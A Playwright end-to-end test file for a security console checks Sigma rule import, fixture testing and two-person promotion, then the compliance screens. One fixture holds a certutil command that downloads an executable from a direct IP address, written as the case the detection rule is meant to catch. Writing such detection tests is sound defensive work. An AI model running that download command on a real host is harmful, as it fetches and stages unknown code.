import { expect, test } from '@playwright/test';
import { readFileSync } from 'node:fs';
import { randomUUID } from 'node:crypto';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { as, confirmReauthIfAsked, goTo, requireLiveStack, signIn, signOut } from './support/live';

/**
 * Administration against the LIVE stack: detection-rule import and two-person promotion with a REAL SigmaHQ rule, and the
 * compliance screen (audit chain verify, retention, export, metering). Real sign-in, real UI actions, and an API check of the
 * resulting state after each step. Nothing is faked or intercepted.
 */
requireLiveStack();
test.setTimeout(240_000);
test.use({ trace: 'off' });

const REPO = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..'); // the package is an ES module: no __dirname
/** A real rule from the SigmaHQ dataset (data/datasets/sigma). It is known to pass the product's validator and engine. */
const SIGMA_FILE = path.join(REPO, 'data/datasets/sigma/rules/rules/windows/process_creation/proc_creation_win_certutil_download_direct_ip.yml');

/** The fixtures belong to the product's own test feature (the rule needs one `match` and one `no_match` event). Wazuh-shaped Windows events. */
function fixtures() {
  const event = (cmd: string) => ({
    timestamp: '2026-11-01T10:00:00.000+0000',
    rule: { level: 8, description: 'process created', id: '92057', groups: ['windows'] },
    agent: { id: '001', name: 'ws-1', ip: '10.0.0.5' },
    manager: { name: 'wazuh-e2e' },
    id: '1.1',
    decoder: { name: 'windows_eventchannel' },
    location: 'EventChannel',
    full_log: cmd,
    data: { win: { eventdata: { image: 'C:\\Windows\\System32\\certutil.exe', commandLine: cmd, originalFileName: 'CertUtil.exe' }, system: { eventID: '1', providerName: 'Microsoft-Windows-Sysmon' } } },
  });
  return [
    { name: 'direct-ip-download', source: 'wazuh', expect: 'match', event: event('certutil.exe -urlcache -split -f http://185.199.108.10/p.exe p.exe') },
    { name: 'store-listing', source: 'wazuh', expect: 'no_match', event: event('certutil.exe -viewstore my') },
  ];
}

let promotedRuleId: string | undefined;
// This test promotes a real rule in the tenant: whatever happens, it is switched off again here so no run leaves a running rule behind.
test.afterEach(async ({ page }) => {
  if (!promotedRuleId) return;
  const id = promotedRuleId;
  promotedRuleId = undefined;
  const mgr = await as(page, 'manager');
  const r = (await mgr.get<{ status: string }>(`/v1/rules/${id}`)).data;
  if (r?.status === 'production') await mgr.post(`/v1/rules/${id}/disable`, { reason: 'e2e cleanup: the Sigma promotion test did not finish' });
});

test('detection rules: import Sigma, run tests, two-person promotion', async ({ page }) => {
  // The real SigmaHQ rule with a fresh id and title (each run imports its own rule) and the product's fixtures appended.
  const stamp = Date.now();
  let yaml = readFileSync(SIGMA_FILE, 'utf8');
  const original = /^title: (.+)$/m.exec(yaml)![1]!.trim();
  const title = `${original} [e2e ${stamp}]`;
  yaml = yaml.replace(/^id: .+$/m, `id: ${randomUUID()}`).replace(/^title: .+$/m, `title: ${title}`);
  yaml += `\nfixtures: ${JSON.stringify(fixtures())}\n`;

  // The API refuses promotion by the rule's author (PERMISSION_DENIED, author_cannot_promote), so three different people take part:
  // a responder imports and tests the rule, a SOC manager requests promotion, an admin approves.
  await signIn(page, 'responder');
  await goTo(page, '/rules', /Detection rules/);
  await page.getByRole('button', { name: 'Import Sigma' }).click();
  const imp = page.getByRole('dialog', { name: 'Import a Sigma rule' });
  await imp.getByLabel('Sigma YAML').fill(yaml);
  await imp.getByRole('button', { name: 'Import' }).click();
  const rule = page.getByRole('dialog', { name: title });
  await expect(rule.getByRole('link', { name: 'T1105' })).toBeVisible({ timeout: 30_000 });
  await expect(rule.getByRole('button', { name: 'Request promotion' })).toBeDisabled(); // untested
  const author = await as(page, 'responder');
  const listed = async () => ((await author.get<{ id: string; title: string; status: string; version: number; promoted_by: string | null; promotion: { requested_by: string } | null; last_test: { passed: boolean } | null }[]>('/v1/rules')).data ?? []).find((r) => r.title === title);
  let row = await listed();
  expect(row, 'the imported rule is in GET /v1/rules').toBeTruthy();
  expect(row).toMatchObject({ status: 'draft', promoted_by: null, promotion: null, last_test: null });

  await rule.getByRole('button', { name: 'Run tests' }).click();
  await expect(page.getByText('All fixtures passed')).toBeVisible({ timeout: 30_000 });
  row = await listed();
  expect(row).toMatchObject({ status: 'testing', last_test: { passed: true } });

  // A responder holds no promotion permission: the console disables the button and the API refuses with 403.
  await expect(rule.getByRole('button', { name: 'Request promotion' })).toBeDisabled();
  expect((await author.post(`/v1/rules/${row!.id}/promote`)).status, 'the responder is refused by the API').toBe(403);
  await page.keyboard.press('Escape');

  // A different person, the SOC manager, requests promotion.
  await signOut(page);
  await signIn(page, 'manager');
  const managerId = (await (await as(page, 'manager')).get<{ user: { id: string } }>('/v1/me')).data!.user.id;
  const mgr = await as(page, 'manager');
  await goTo(page, '/rules', /Detection rules/);
  await page.getByRole('button', { name: title }).click();
  const rule2 = page.getByRole('dialog', { name: title });
  await rule2.getByRole('button', { name: 'Request promotion' }).click();
  await expect(page.getByText('Promotion requested')).toBeVisible();
  // the proposer cannot approve their own request (UI) and the API refuses it too
  await expect(rule2.getByRole('button', { name: 'Approve promotion' })).toBeDisabled();
  await expect(rule2.getByText(/Two-person rule: you requested this promotion/)).toBeVisible();
  row = await listed();
  expect(row!.promotion?.requested_by).toBe(managerId);
  const self = await mgr.post(`/v1/rules/${row!.id}/promote`);
  expect(self.status, 'self-approval is refused by the API').toBe(403);
  expect((self.error as { message?: string } | null)?.message ?? '').toMatch(/Two-person|someone other than/);
  await page.keyboard.press('Escape');

  // a second person (the admin) approves
  await signOut(page);
  await signIn(page, 'admin');
  const adminId = (await (await as(page, 'admin')).get<{ user: { id: string } }>('/v1/me')).data!.user.id;
  await goTo(page, '/rules', /Detection rules/);
  await page.getByRole('button', { name: title }).click();
  const r2 = page.getByRole('dialog', { name: title });
  await expect(r2.getByText(/Requested by/)).toBeVisible();
  await r2.getByRole('button', { name: 'Approve promotion' }).click();
  await expect(page.getByText('Promoted to production')).toBeVisible({ timeout: 30_000 });
  row = ((await (await as(page, 'admin')).get<{ id: string; title: string; status: string; promoted_by: string | null; version: number }[]>('/v1/rules')).data ?? []).find((r) => r.title === title) as typeof row;
  expect(row).toMatchObject({ status: 'production', promoted_by: adminId });
  promotedRuleId = row!.id;
  expect(adminId).not.toBe(managerId);
  const dl = page.waitForEvent('download');
  await r2.getByRole('button', { name: 'Export YAML' }).click();
  expect((await dl).suggestedFilename()).toMatch(/\.ya?ml$/);
  // the audit log recorded both halves of the two-person promotion
  const audit = await (await as(page, 'admin')).get<{ action: string }[]>(`/v1/audit-events?resource=${encodeURIComponent(`rule:${row!.id}`)}&limit=50`);
  const actions = (audit.data ?? []).map((e) => e.action);
  expect(actions).toEqual(expect.arrayContaining(['rule.import', 'rule.test', 'rule.promote.request', 'rule.promote']));

  // switched off at the end (the SOC manager, reason required): the rule stops running and the audit log says who and why
  const off = await (await as(page, 'manager')).post<{ status: string; disabled: { reason: string } | null }>(`/v1/rules/${row!.id}/disable`, { reason: 'e2e cleanup: the Sigma promotion test is finished' });
  expect(off.status, JSON.stringify(off.error)).toBe(200);
  expect(off.data).toMatchObject({ status: 'disabled', disabled: { reason: expect.stringContaining('e2e cleanup') } });
  promotedRuleId = undefined;
});

test('compliance: audit sink verify, retention validation, export with checksums, metering CSV', async ({ page }) => {
  await signIn(page, 'admin');
  const admin = await as(page, 'admin');
  await goTo(page, '/admin/compliance', /compliance/i);
  await page.getByRole('button', { name: 'Verify hash chain' }).click();
  await expect(page.getByText(/Chain intact through/)).toBeVisible({ timeout: 60_000 });

  await page.getByRole('tab', { name: 'Retention' }).click();
  const before = (await admin.get<{ days: { audit: number } }>('/v1/admin/retention')).data!.days.audit;
  const audit = page.getByLabel('Audit (days)');
  await audit.fill('100');
  await expect(page.getByText('Audit needs 365–3650 days.')).toBeVisible();
  await expect(page.getByRole('button', { name: 'Save retention' })).toBeDisabled();
  // change to a valid neighbouring value, prove it through the API, then put the original back
  const changed = before >= 3650 ? before - 1 : before + 1;
  await audit.fill(String(changed));
  await page.getByRole('button', { name: 'Save retention' }).click();
  await confirmReauthIfAsked(page);
  await expect(page.getByText('Retention saved')).toBeVisible();
  expect((await admin.get<{ days: { audit: number } }>('/v1/admin/retention')).data!.days.audit).toBe(changed);
  await audit.fill(String(before));
  await page.getByRole('button', { name: 'Save retention' }).click();
  await confirmReauthIfAsked(page);
  await expect.poll(async () => (await admin.get<{ days: { audit: number } }>('/v1/admin/retention')).data!.days.audit, { timeout: 20_000 }).toBe(before);

  await page.getByRole('tab', { name: 'Data export' }).click();
  // Earlier runs leave exports in the list, so "a manifest is shown" proves nothing: this run's export is a manifest checksum that was not there before.
  const manifestsBefore = new Set(await page.getByText(/Manifest sha256/).allInnerTexts());
  await page.getByRole('button', { name: 'Start full export' }).click();
  await confirmReauthIfAsked(page);
  await expect(page.getByText('Export started')).toBeVisible();
  await expect.poll(async () => (await page.getByText(/Manifest sha256/).allInnerTexts()).filter((t) => !manifestsBefore.has(t)).length, { timeout: 120_000 }).toBeGreaterThan(0);
  await expect(page.getByRole('table', { name: /^Files in / }).getByText(/sha256 [0-9a-f]{16}/).first()).toBeVisible();

  await page.getByRole('tab', { name: 'Usage metering' }).click();
  await expect(page.getByText('Ingested events', { exact: true })).toBeVisible();
  const dl = page.waitForEvent('download');
  await page.getByRole('button', { name: 'Download CSV' }).click();
  expect((await dl).suggestedFilename()).toMatch(/\.csv$/);
});
